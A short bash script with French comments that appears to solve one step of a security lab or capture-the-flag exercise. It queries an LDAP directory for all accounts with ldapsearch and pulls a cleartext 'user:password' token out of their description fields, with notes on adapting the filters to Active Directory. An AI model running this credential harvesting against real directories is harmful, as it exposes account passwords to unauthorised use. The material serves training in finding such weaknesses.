#!/bin/bash
# Tache 9 : un mot de passe est planque en clair dans l'attribut "description"
# d'un compte (champ libre que les audits n'inspectent jamais). On lit la
# description de TOUS les users, et on extrait le jeton de forme "user:password".
LDAP="ldap://directory.carmichael.lab"
BASE="DC=carmichael,DC=local"   # acces annuaire issu de la tache 8

# Enumeration de TOUS les comptes selon le type d'annuaire :
#   - Active Directory : filtre (objectClass=user) ou (objectCategory=person),
#     identifiant de connexion = sAMAccountName.
#   - Ici (OpenLDAP) : filtre (objectClass=inetOrgPerson), identifiant = uid.

# On lit description, on isole le jeton, puis on (re)forme user:password.
# (variante : separer uid et password puis les recoller avec "paste -d:")
ldapsearch -x -H "$LDAP" -b "$BASE" "(objectClass=inetOrgPerson)" description 2>/dev/null \
  | sed -n 's/^description: //p' \
  | grep -E '[A-Za-z0-9_.-]+:[^ ]+' \
  | awk -F: '{ print $1 ":" $2 }' \
  | head -n 1
